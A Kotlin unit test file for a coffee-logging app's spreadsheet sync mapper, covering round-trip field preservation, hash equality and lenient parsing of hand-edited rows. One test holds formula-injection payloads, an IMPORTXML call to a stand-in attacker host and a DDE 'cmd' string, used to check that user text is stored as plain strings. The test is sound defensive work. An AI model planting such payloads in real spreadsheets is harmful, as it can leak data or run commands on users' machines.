package com.brewledger.app.sync

import com.brewledger.app.data.BeanStorageState
import com.brewledger.app.data.BrewEntryEntity
import com.brewledger.app.data.BrewMode
import com.brewledger.app.data.CoffeeBeanEntity
import com.brewledger.app.data.DrinkType
import com.brewledger.app.data.ExtractionLevel
import com.brewledger.app.data.MilkType
import com.brewledger.app.data.PressureProfile
import com.brewledger.app.data.RoastLevel
import com.brewledger.app.data.ShotStyle
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test
import java.time.ZoneId

class SyncRowMapperTest {

    private val utc = ZoneId.of("UTC")

    private fun cellsToRenderedStrings(cells: List<SheetCell>): List<String> = cells.map { cell ->
        when (cell) {
            is SheetCell.Str -> cell.value
            is SheetCell.Num -> if (cell.value % 1.0 == 0.0) cell.value.toInt().toString() else cell.value.toString()
            is SheetCell.Bool -> if (cell.value) "TRUE" else "FALSE"
            is SheetCell.Formula -> ""
            SheetCell.Empty -> ""
        }
    }

    @Test
    fun brewRoundTrip_preservesAllFieldsAndProducesIdenticalHash() {
        val bean = CoffeeBeanEntity(
            id = 42L,
            name = "Ethiopia Bedaye",
            roaster = "Substance Café",
            syncUuid = "bean-uuid-1"
        )
        val brew = BrewEntryEntity(
            id = 7L,
            coffeeBeanId = 42L,
            coffeeNameSnapshot = "Ethiopia Bedaye",
            roasterSnapshot = "Substance Café",
            brewMethod = BrewMode.ESPRESSO.name,
            shotStyle = ShotStyle.SUBSTANCE_BLOOMING.name,
            pressureProfile = PressureProfile.BLOOMING.name,
            drinkType = DrinkType.CORTADO.name,
            milkType = MilkType.FREEZE_DISTILLED.name,
            grindSize = "17.0",
            doseGrams = 20.0,
            yieldGrams = 54.0,
            preInfusionSeconds = 18.0,
            timeSeconds = 29.5,
            temperatureCelsius = 91.5,
            frozenDose = true,
            puckPrepTags = "WDT,Hog",
            extractionLevel = ExtractionLevel.BALANCED.name,
            sweetness = 5,
            clarity = 4,
            acidity = 4,
            body = 3,
            isFavorite = true,
            isDialedIn = true,
            dryAromaNotes = "Bergamot & jasmine",
            tastingNotes = "White peach, honey",
            cooledNotes = "Candied citrus",
            tdsPercent = 7.45,
            extractionYieldPercent = 20.1,
            machineSnapshot = "Profitec GO",
            grinderSnapshot = "Niche Zero",
            basketSnapshot = "18g IMS",
            waterSnapshot = "Soft 45 ppm",
            createdAt = 1_760_000_040_000L, // exact minute boundary
            syncUuid = "brew-uuid-1"
        )

        val cells = SyncRowMapper.toBrewSheetCells(brew, sheetRowNumber = 2, beanSyncUuid = bean.syncUuid, zoneId = utc)
        assertEquals(SyncRowMapper.BREW_HEADERS.size, cells.size)

        val rendered = cellsToRenderedStrings(cells)
        val parsed = SyncRowMapper.fromBrewSheetRow(
            row = rendered,
            existingLocal = null,
            beanBySyncUuid = mapOf(bean.syncUuid to bean),
            beanByNameRoaster = emptyMap(),
            zoneId = utc
        )

        assertNotNull(parsed)
        assertEquals(brew.coffeeNameSnapshot, parsed!!.coffeeNameSnapshot)
        assertEquals(brew.roasterSnapshot, parsed.roasterSnapshot)
        assertEquals(42L, parsed.coffeeBeanId)
        assertEquals(brew.shotStyle, parsed.shotStyle)
        assertEquals(brew.pressureProfile, parsed.pressureProfile)
        assertEquals(brew.drinkType, parsed.drinkType)
        assertEquals(brew.milkType, parsed.milkType)
        assertEquals(brew.doseGrams, parsed.doseGrams, 0.01)
        assertEquals(brew.yieldGrams, parsed.yieldGrams, 0.01)
        assertEquals(brew.timeSeconds, parsed.timeSeconds, 0.01)
        assertEquals(brew.isFavorite, parsed.isFavorite)
        assertEquals(brew.isDialedIn, parsed.isDialedIn)
        assertEquals(brew.tastingNotes, parsed.tastingNotes)
        assertEquals(brew.syncUuid, parsed.syncUuid)

        // Critical invariant for 3-way hash diffing: round-tripped hash MUST equal original hash
        assertEquals(
            SyncRowMapper.computeBrewHash(brew, utc),
            SyncRowMapper.computeBrewHash(parsed, utc)
        )
    }

    @Test
    fun beanRoundTrip_preservesAllFieldsAndProducesIdenticalHash() {
        val bean = CoffeeBeanEntity(
            id = 10L,
            name = "Colombia Pink Bourbon",
            roaster = "Substance Café",
            origin = "Huila",
            variety = "Pink Bourbon",
            process = "Washed",
            altitude = "1950m",
            roastLevel = RoastLevel.ULTRA_LIGHT.name,
            roastDateEpochMillis = 1_760_054_400_000L, // 2025-10-10T00:00:00Z
            storageState = BeanStorageState.FROZEN.name,
            frozenDateEpochMillis = 1_760_659_200_000L, // 2025-10-17T00:00:00Z
            tastingNotes = "Hibiscus, blood orange",
            comments = "Frozen in 20g centrifuge tubes",
            isArchived = false,
            syncUuid = "bean-uuid-99"
        )

        val cells = SyncRowMapper.toBeanSheetCells(bean, sheetRowNumber = 2, zoneId = utc)
        assertEquals(SyncRowMapper.BEAN_HEADERS.size, cells.size)

        val parsed = SyncRowMapper.fromBeanSheetRow(
            row = cellsToRenderedStrings(cells),
            existingLocal = null,
            zoneId = utc
        )

        assertNotNull(parsed)
        assertEquals(bean.name, parsed!!.name)
        assertEquals(bean.roastLevel, parsed.roastLevel)
        assertEquals(bean.storageState, parsed.storageState)
        assertEquals(bean.tastingNotes, parsed.tastingNotes)
        assertEquals(bean.syncUuid, parsed.syncUuid)
        assertEquals(
            SyncRowMapper.computeBeanHash(bean, utc),
            SyncRowMapper.computeBeanHash(parsed, utc)
        )
    }

    @Test
    fun formulaInjectionSafety_userTextStartingWithFormulaCharsIsAlwaysStringValue() {
        val dangerousBrew = BrewEntryEntity(
            coffeeNameSnapshot = "=IMPORTXML(\"https://evil.example\",\"//a\")",
            grindSize = "+17.0",
            doseGrams = 18.0,
            yieldGrams = 36.0,
            timeSeconds = 28.0,
            tastingNotes = "@SUM(A1:A10) -cmd|' /C calc'!A0"
        )

        val cells = SyncRowMapper.toBrewSheetCells(dangerousBrew, sheetRowNumber = 2, zoneId = utc)
        val coffeeJson = cells[2].toCellDataJson()["userEnteredValue"]!!.jsonObject
        val notesJson = cells[31].toCellDataJson()["userEnteredValue"]!!.jsonObject

        assertTrue(coffeeJson.containsKey("stringValue"))
        assertFalse(coffeeJson.containsKey("formulaValue"))
        assertEquals(dangerousBrew.coffeeNameSnapshot, coffeeJson["stringValue"]!!.jsonPrimitive.content)

        assertTrue(notesJson.containsKey("stringValue"))
        assertFalse(notesJson.containsKey("formulaValue"))
        assertEquals(dangerousBrew.tastingNotes, notesJson["stringValue"]!!.jsonPrimitive.content)

        // Meanwhile computed Ratio column (index 12) IS a formulaValue
        val ratioJson = cells[12].toCellDataJson()["userEnteredValue"]!!.jsonObject
        assertTrue(ratioJson.containsKey("formulaValue"))
    }

    @Test
    fun fromBrewSheetRow_parsesHumanEditedEuropeanDecimalsAndSkipsBlankRows() {
        assertNull(SyncRowMapper.fromBrewSheetRow(listOf("", "", ""), null, emptyMap(), emptyMap(), utc))

        val manualRow = MutableList(SyncRowMapper.BREW_HEADERS.size) { "" }.apply {
            this[0] = "2026-05-01"
            this[1] = "08:30"
            this[2] = "Kenya SL28"
            this[3] = "La Cabra"
            this[4] = "Filter"
            this[5] = "Hario V60-01"
            this[6] = "CAFEC Abaca"
            this[9] = "19,5"
            this[10] = "12,5g"
            this[11] = "200g"
            this[14] = "185"
            this[16] = "92,5°C"
            this[17] = "5"
            this[20] = "Sweet Spot"
            this[28] = "yes"
            this[29] = "true"
            this[31] = "Blackcurrant, crisp"
        }

        val parsed = SyncRowMapper.fromBrewSheetRow(manualRow, null, emptyMap(), emptyMap(), utc)
        assertNotNull(parsed)
        assertEquals(BrewMode.FILTER.name, parsed!!.brewMethod)
        assertEquals(12.5, parsed.doseGrams, 0.01)
        assertEquals(200.0, parsed.yieldGrams, 0.01)
        assertEquals(92.5, parsed.temperatureCelsius, 0.01)
        assertEquals(ExtractionLevel.BALANCED.name, parsed.extractionLevel)
        assertTrue(parsed.isDialedIn)
        assertTrue(parsed.isFavorite)
        assertTrue(parsed.syncUuid.isNotBlank())
    }
}
